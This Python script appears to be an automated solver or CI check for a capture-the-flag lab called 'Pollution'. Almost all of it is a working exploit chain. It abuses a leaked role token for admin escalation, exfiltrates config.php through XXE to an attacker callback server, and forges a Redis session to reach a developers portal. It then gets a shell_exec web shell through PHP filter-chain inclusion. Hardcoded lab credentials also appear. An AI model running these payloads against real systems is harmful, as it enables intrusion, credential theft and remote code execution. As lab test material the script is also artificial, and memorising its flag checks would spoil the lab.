#!/usr/bin/env python3
from __future__ import annotations

import base64
import os
import re
import secrets
import socket
import subprocess
import tempfile
import threading
import time
import urllib.parse
import xml.etree.ElementTree as ET
from html.parser import HTMLParser
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

import requests
from php_filter_chain_generator import generate_filter_chain

BASE = "http://collect.htb"
FORUM = "http://forum.collect.htb"
DEVELOPERS = "http://developers.collect.htb"
CALLBACK_HOST = "pollution-attacker"
CALLBACK_PORT = 8001
EXPECTED_WEB = os.environ["EXPECTED_WEB_FLAG"]
EXPECTED_USER = os.environ["EXPECTED_USER_FLAG"]
EXPECTED_ROOT = os.environ["EXPECTED_ROOT_FLAG"]
DB_PASSWORD = os.environ.get("DB_PASSWORD", "Str0ngP4ssw0rdB*12@1")
REDIS_PASSWORD = os.environ.get("REDIS_PASSWORD", "COLLECTR3D1SPASS")


def check(condition: bool, message: str) -> None:
    if not condition:
        raise AssertionError(message)
    print("[PASS] " + message, flush=True)


class Inputs(HTMLParser):
    def __init__(self):
        super().__init__()
        self.values = {}

    def handle_starttag(self, tag, attrs):
        if tag.lower() != "input":
            return
        item = dict(attrs)
        name = item.get("name")
        if name:
            self.values[name] = item.get("value", "")


class CallbackState:
    file_path = "/var/www/collect/public/config.php"
    data = None
    event = threading.Event()


class CallbackHandler(BaseHTTPRequestHandler):
    def do_GET(self):
        if self.path == "/xxe.dtd":
            dtd = (
                '<!ENTITY % file SYSTEM "php://filter/convert.base64-encode/resource='
                + CallbackState.file_path
                + '">\n'
                '<!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM '
                "'http://"
                + CALLBACK_HOST
                + ':'
                + str(CALLBACK_PORT)
                + '/exfil?%file;'>">\n'
                '%eval;\n%exfil;\n'
            )
            body = dtd.encode()
            self.send_response(200)
            self.send_header("Content-Type", "application/xml")
            self.send_header("Content-Length", str(len(body)))
            self.end_headers()
            self.wfile.write(body)
            return
        if self.path.startswith("/exfil?"):
            CallbackState.data = urllib.parse.unquote(self.path.split("?", 1)[1])
            CallbackState.event.set()
            self.send_response(204)
            self.end_headers()
            return
        self.send_response(404)
        self.end_headers()

    def log_message(self, *_):
        pass


def start_callback_server() -> ThreadingHTTPServer:
    server = ThreadingHTTPServer(("0.0.0.0", CALLBACK_PORT), CallbackHandler)
    threading.Thread(target=server.serve_forever, daemon=True).start()
    return server


def get_role_token() -> str:
    forum = requests.Session()
    page = forum.get(FORUM + "/member.php?action=register", timeout=15)
    check(page.status_code == 200, "MyBB registration page is available")
    parser = Inputs()
    parser.feed(page.text)
    username = "forum_" + secrets.token_hex(4)
    password = "Forum-CI-" + secrets.token_urlsafe(10)
    email = username + "@example.test"
    fields = dict(parser.values)
    fields.update({
        "action": "do_register",
        "username": username,
        "password": password,
        "password2": password,
        "email": email,
        "email2": email,
        "acceptterms": "1",
    })
    registered = forum.post(FORUM + "/member.php", data=fields, timeout=20, allow_redirects=True)
    check(registered.status_code == 200, "MyBB registration request completes")
    login_page = forum.get(FORUM + "/member.php?action=login", timeout=15)
    login_parser = Inputs()
    login_parser.feed(login_page.text)
    login_fields = dict(login_parser.values)
    login_fields.update({"action": "do_login", "username": username, "password": password, "remember": "yes"})
    logged_in = forum.post(FORUM + "/member.php", data=login_fields, timeout=15, allow_redirects=True)
    check(logged_in.status_code == 200, "MyBB member login completes")

    board = forum.get(FORUM + "/forumdisplay.php?fid=2", timeout=15)
    check("I had problems with the Pollution API" in board.text, "Employee forum contains the API investigation thread")
    thread_ids = re.findall(r"showthread\.php\?tid=(\d+)", board.text)
    attachment_id = None
    for tid in thread_ids:
        thread = forum.get(FORUM + "/showthread.php?tid=" + tid, timeout=15)
        if "I had problems with the Pollution API" in thread.text:
            match = re.search(r"attachment\.php\?aid=(\d+)", thread.text)
            if match:
                attachment_id = match.group(1)
                break
    check(attachment_id is not None, "API investigation thread exposes its real MyBB attachment")
    attachment = forum.get(FORUM + "/attachment.php?aid=" + attachment_id, timeout=15)
    check(attachment.status_code == 200 and b"<items" in attachment.content, "Registered employee can download the Burp history")
    export = ET.fromstring(attachment.content)
    for request_node in export.findall(".//request"):
        if not request_node.text:
            continue
        raw = base64.b64decode("".join(request_node.text.split())).decode("utf-8", "replace")
        match = re.search(r"token=([a-f0-9]{32})", raw)
        if match:
            return match.group(1)
    raise AssertionError("role-management token not present in the downloaded Burp history")


def register_main_user() -> requests.Session:
    session = requests.Session()
    page = session.get(BASE + "/register", timeout=10)
    check(page.status_code == 200, "Collect registration page renders")
    username = "ci_" + secrets.token_hex(4)
    password = "CI-Pollution-" + secrets.token_urlsafe(10)
    result = session.post(BASE + "/register", data={
        "action": "register",
        "username": username,
        "password": password,
        "display_name": "Pollution CI Tester",
    }, timeout=10, allow_redirects=True)
    check(result.status_code == 200 and "Account created" in result.text, "Collect registration creates an account")
    login = session.post(BASE + "/login", data={
        "action": "login",
        "username": username,
        "password": password,
    }, timeout=10, allow_redirects=True)
    check(login.status_code == 200, "Collect login succeeds")
    check(bool(session.cookies.get("PHPSESSID")), "Collect issues a PHPSESSID")
    return session


def promote_collect_account(session: requests.Session, role_token: str) -> None:
    response = session.post(BASE + "/set/role/admin", data={"token": role_token}, timeout=10, allow_redirects=False)
    check(response.status_code == 302 and response.headers.get("Location") == "/admin",
          "Burp token grants the Collect account administrative access")
    admin = session.get(BASE + "/admin", timeout=10)
    check(admin.status_code == 200 and "Manage API" in admin.text, "Collect admin API console is available")


def register_internal_api_user(session: requests.Session) -> tuple[str, str]:
    username = "api_" + secrets.token_hex(4)
    password = "Api-CI-" + secrets.token_urlsafe(12)
    xml = (
        '<?xml version="1.0" encoding="UTF-8"?>'
        '<root><method>POST</method><uri>/auth/register</uri>'
        f'<user><username>{username}</username><password>{password}</password></user></root>'
    )
    response = session.post(BASE + "/api", data={"manage_api": xml}, timeout=15)
    check(response.status_code == 200 and response.json().get("Status") == "Ok",
          "Collect XML proxy creates a real internal API account")
    return username, password


def trigger_xxe(session: requests.Session, server: ThreadingHTTPServer) -> str:
    CallbackState.file_path = "/var/www/collect/public/config.php"
    CallbackState.data = None
    CallbackState.event.clear()
    xml = (
        '<?xml version="1.0"?>'
        '<!DOCTYPE root [<!ENTITY % remote SYSTEM "http://'
        + CALLBACK_HOST + ':' + str(CALLBACK_PORT)
        + '/xxe.dtd">%remote;]>'
        '<root><method>GET</method><uri>/documentation</uri></root>'
    )
    response = session.post(BASE + "/api", data={"manage_api": xml}, timeout=20)
    check(response.status_code == 200, "XML API accepts the request containing the external DTD")
    check(CallbackState.event.wait(10), "PHP XML parser performs the out-of-band entity request")
    decoded = base64.b64decode(CallbackState.data).decode("utf-8", "replace")
    check("COLLECT_DB_PASS" in decoded and "COLLECT_ADMIN_TOKEN" in decoded,
          "XXE discloses the real Collect configuration file")
    return decoded


def reuse_redis_session(session: requests.Session) -> str:
    session_id = session.cookies.get("PHPSESSID")
    key = "PHPREDIS_SESSION:" + session_id
    result = subprocess.run([
        "redis-cli", "-h", "pollution-target", "-p", "6379", "-a", REDIS_PASSWORD,
        "SET", key, "auth|b:1;"
    ], text=True, capture_output=True, timeout=10)
    check(result.returncode == 0 and "OK" in result.stdout, "Redis session record is modified")
    response = requests.get(
        DEVELOPERS + "/index.php?page=home",
        auth=("developers_group", "r0cket"),
        cookies={"PHPSESSID": session_id},
        timeout=15
    )
    check(response.status_code == 200 and "Integration overview" in response.text,
          "The reused PHPSESSID opens the developers portal")
    check(EXPECTED_WEB in response.text, "Developer integration record reveals the Web Flag")
    return session_id


def get_www_data_shell(session_id: str) -> str:
    code = "<?php echo shell_exec($_GET['cmd']); ?>"
    encoded = base64.b64encode(code.encode()).decode().replace("=", "")
    chain = generate_filter_chain(encoded)
    response = requests.get(
        DEVELOPERS + "/index.php",
        params={"page": chain, "cmd": "id"},
        auth=("developers_group", "r0cket"),
        cookies={"PHPSESSID": session_id},
        timeout=30
    )
    check(response.status_code == 200 and "uid=33(www-data)" in response.text,
          "PHP filter-chain inclusion executes as www-data")
    return session_id
